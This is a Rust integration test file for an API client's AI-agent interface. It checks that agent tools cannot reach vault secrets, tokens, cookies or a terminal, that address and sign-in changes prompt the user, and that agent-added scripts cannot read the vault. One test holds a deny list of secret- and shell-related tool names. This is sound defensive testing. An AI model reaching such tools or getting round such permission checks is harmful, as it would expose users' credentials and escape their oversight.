    if let Ok(mut stream) = tokio::net::UnixStream::connect(path).await {
        let _ = stream.write_all(format!("{line}\n").as_bytes()).await;
        let _ = stream.read_to_string(&mut told).await;
    }
    told
}

/// Another process on the same data, as `apivo mcp` is.
fn beside(bench: &Bench) -> App {
    App::start_beside(Options {
        key: Arc::new(FileKey(bench.data_dir().join("key"))),
        data_dir: bench.data_dir(),
        shell: Shell::Off,
        program: None,
        bin_dirs: vec![],
    })
    .unwrap()
}

#[test]
fn no_tool_reaches_a_secret_or_a_permission() {
    // The allow list is what `route` checks; these must never be in it.
    let source = include_str!("../../src/domain/agent/run.rs");
    let start = source.find("const ALLOWED").unwrap();
    let list = &source[start..start + source[start..].find("];").unwrap()];
    for banned in [
        "variables.reveal",
        "vault.",
        "token.",
        "cookies.",
        "keystore.",
        "settings.setSecret",
        "asks.answer",
        "terminal.",
        "trash.purge",
        "history.clear",
        "workspace.remove",
        "git.",
        "sync.",
        "remote.",
        "commandLine.",
        "scan.",
        "agent.",
        "file.",
    ] {
        assert!(!list.contains(&format!("\"{banned}")), "{banned}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_turn_grant_never_covers_an_address_or_a_sign_in() {
    let shop = shop().await;
    let bench = &shop.bench;
    let user = User::agreeing(bench);
    let r = revision(bench, &shop.get).await;
    agent(bench, "edit", change(&shop.get, &r, "/name", json!("List"))).await;
    // A variable an address is written with is an address, whether patched or set.
    let r = revision(bench, &shop.collection).await;
    let patch = change(
        &shop.collection,
        &r,
        "/variables/0/value",
        json!("http://a.test"),
    );
    agent(bench, "edit", patch).await;
    let set = json!({ "scope": shop.collection, "values": [{ "name": "base", "value": "http://b.test" }] });
    agent(bench, "set_variables", set).await;
    let plain =
        json!({ "scope": shop.collection, "values": [{ "name": "region", "value": "eu" }] });
    agent(bench, "set_variables", plain).await;
    // Another collection has other variables and another sign-in.
    let other = bench
        .add(None, json!({ "kind": "collection", "name": "Other" }))
        .await;
    agent(bench, "move", json!({ "ids": [shop.get], "inside": other })).await;
    assert_eq!(
        user.kinds(),
        ["connect", "change", "sensitive", "sensitive", "sensitive"]
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn many_items_are_replaced_run_and_undone_by_the_agent() {
    let shop = shop().await;
    let bench = &shop.bench;
    let user = User::agreeing(bench);
    user_sends(&shop, &shop.get).await;
    let sent = shop.server.requests().len();
    let test =
        json!({ "afterResponse": "pm.test('fine', () => pm.response.to.have.status(500));" });
    let r = revision(bench, &shop.get).await;
    agent(bench, "edit", change(&shop.get, &r, "/scripts", test)).await;
    let ran = agent(bench, "run_tests", json!({ "items": [shop.collection] })).await;
    assert_eq!(ran["counts"]["done"], 2, "{ran}");
    assert_eq!(ran["failures"][0]["request"], "Get orders", "{ran}");
    assert_eq!(shop.server.requests().len(), sent + 2);
    let question = user.last()["action"].clone();
    assert_eq!(
        (&question["total"], &question["changing"]),
        (&json!(2), &json!(1))
    );

    let replace = json!({ "find": "orders", "replace": "sales", "where": "url" });
    let plan = agent(bench, "replace_text", replace.clone()).await;
    assert_eq!(plan["wouldReplace"], 2, "{plan}");
    assert_eq!(item(bench, &shop.get).await["url"], "{{base}}/orders");
    let mut apply = replace;
    apply["apply"] = json!(true);
    agent(bench, "replace_text", apply).await;
    assert_eq!(
        user.last()["action"]["kind"],
        "sensitive",
        "addresses change"
    );
    assert_eq!(item(bench, &shop.post).await["url"], "{{base}}/sales");

    let undone = agent(bench, "undo", json!({})).await;
    assert_eq!(undone["undone"], 3, "{undone}");
    assert_eq!(undone["sent"].as_array().unwrap().len(), 1, "{undone}");
    assert_eq!(item(bench, &shop.post).await["url"], "{{base}}/orders");
    assert_eq!(item(bench, &shop.get).await["scripts"]["afterResponse"], "");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_file_edited_outside_the_app_opens_no_door() {
    let shop = shop().await;
    let bench = &shop.bench;
    let user = User::new(bench, |about| match about["action"]["kind"] == "connect" {
        true => json!("once"),
        false => json!("deny"),
    });
    user_sends(&shop, &shop.get).await;
    let sent = shop.server.requests().len();
    let read = bench.call("item.read", json!({ "id": shop.get })).await;
    let path = read["path"].as_str().unwrap();
    let elsewhere = shop.server.url("/taken").replace("127.0.0.1", "localhost");
    let text = std::fs::read_to_string(path).unwrap();
    std::fs::write(path, text.replace("{{base}}/orders", &elsewhere)).unwrap();
    refused(bench, "send_request", json!({ "id": shop.get })).await;
    assert_eq!(user.last()["action"]["newPairs"][0]["secret"], "{{token}}");
    assert_eq!(shop.server.requests().len(), sent);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_script_an_agent_adds_does_not_inherit_the_vault() {
    let shop = shop().await;
    let bench = &shop.bench;
    let _user = User::new(bench, |about| match about["type"].as_str() {
        // The user always allows the vault when asked about their own script.
        Some("script") => json!("always"),
        _ => json!("once"),
    });
    bench
        .call("vault.add", json!({ "name": "safe", "value": VAULTED }))
        .await;
    let script = "console.log(await pm.vault.get('safe'));";
    let mut doc = item(bench, &shop.get).await;
    doc["scripts"] = json!({ "afterResponse": script });
    bench
        .call("item.save", json!({ "id": shop.get, "doc": doc }))
        .await;
    user_sends(&shop, &shop.get).await;
    let grants = bench.call("vault.grants", json!({})).await;
    assert_eq!(grants.as_array().unwrap().len(), 1, "{grants}");

    let r = revision(bench, &shop.get).await;
    let other = "console.log('agent', await pm.vault.get('safe'));";
    let patch = change(&shop.get, &r, "/scripts", json!({ "afterResponse": other }));
    agent(bench, "edit", patch).await;
    let got = agent(bench, "send_request", json!({ "id": shop.get })).await;
    let told = said(bench, "read_result", json!({ "id": got["id"] })).await;
    assert!(told.contains("cannot use the vault"), "{told}");
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread")]
async fn the_socket_hangs_up_on_anything_but_its_own_line() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let shop = shop().await;
    let bench = &shop.bench;
    bench.app.listen_for_agents();
    let path = apivo_service::socket_path(&bench.data_dir());
    let connect = async || {
        for _ in 0..100 {
            if let Ok(stream) = tokio::net::UnixStream::connect(&path).await {
                return stream;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        panic!("nothing listens on {}", path.display());
    };
    let answer = async |line: String| {
        let mut stream = connect().await;
        stream.write_all(line.as_bytes()).await.unwrap();
        let mut told = String::new();
        stream.read_to_string(&mut told).await.unwrap();
        told
    };
    assert_eq!(answer("GET / HTTP/1.1\r\nHost: a\r\n\r\n".into()).await, "");
    let mut old = call(bench, "s", "workspace", json!({}));
    old.version = "0.0.1".into();
    let told = answer(format!("{}\n", serde_json::to_string(&old).unwrap())).await;
    assert!(told.contains("Restart your agent session"), "{told}");
    let good = call(bench, "s", "workspace", json!({}));
    let told = answer(format!("{}\n", serde_json::to_string(&good).unwrap())).await;
    assert!(told.contains("Kho"), "{told}");

    let change = json!({ "change": { "agents": { "enabled": false } } });
    bench.call("settings.change", change).await;
    for _ in 0..100 {
        if tokio::net::UnixStream::connect(&path).await.is_err() {
            return;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    panic!("the door stayed open");
}

#[tokio::test(flavor = "multi_thread")]
async fn an_undo_cut_short_can_be_run_again() {
    let shop = shop().await;
    let bench = &shop.bench;
    let _user = User::agreeing(bench);
    let folder = bench
        .add(
            Some(&shop.collection),
            json!({ "kind": "folder", "name": "Old" }),
        )
        .await;
    let r = revision(bench, &shop.get).await;
    agent(
        bench,
        "edit",
        change(&shop.get, &r, "/name", json!("Agent")),
    )
    .await;
    agent(
        bench,
        "move",
        json!({ "ids": [shop.get], "inside": folder }),
    )
    .await;
    agent(bench, "delete", json!({ "ids": [shop.post] })).await;
    let set = json!({ "scope": shop.collection, "values": [{ "name": "region", "value": "eu" }] });
    agent(bench, "set_variables", set).await;
    let turn = bench.call("agent.activity", json!({})).await["turns"][0]["id"].clone();
    bench.call("agent.undo", json!({ "turn": turn })).await;

    // As if the app died after writing the files and before noting it.
    let database = bench.data_dir().join("apivo.db");
    let connection = rusqlite::Connection::open(database).unwrap();
    connection
        .execute_batch("UPDATE agent_step SET state = ''; UPDATE agent_turn SET undone_at = NULL;")
        .unwrap();
    drop(connection);
    let report = bench.call("agent.undo", json!({ "turn": turn })).await;
    assert_eq!(report["needsChoice"], json!([]), "{report}");
    let read = bench.call("item.read", json!({ "id": shop.get })).await;
    assert_eq!(read["doc"]["name"], "Get orders");
    assert_eq!(read["ancestors"], json!([shop.collection]));
    assert_eq!(item(bench, &shop.post).await["name"], "Create order");
}
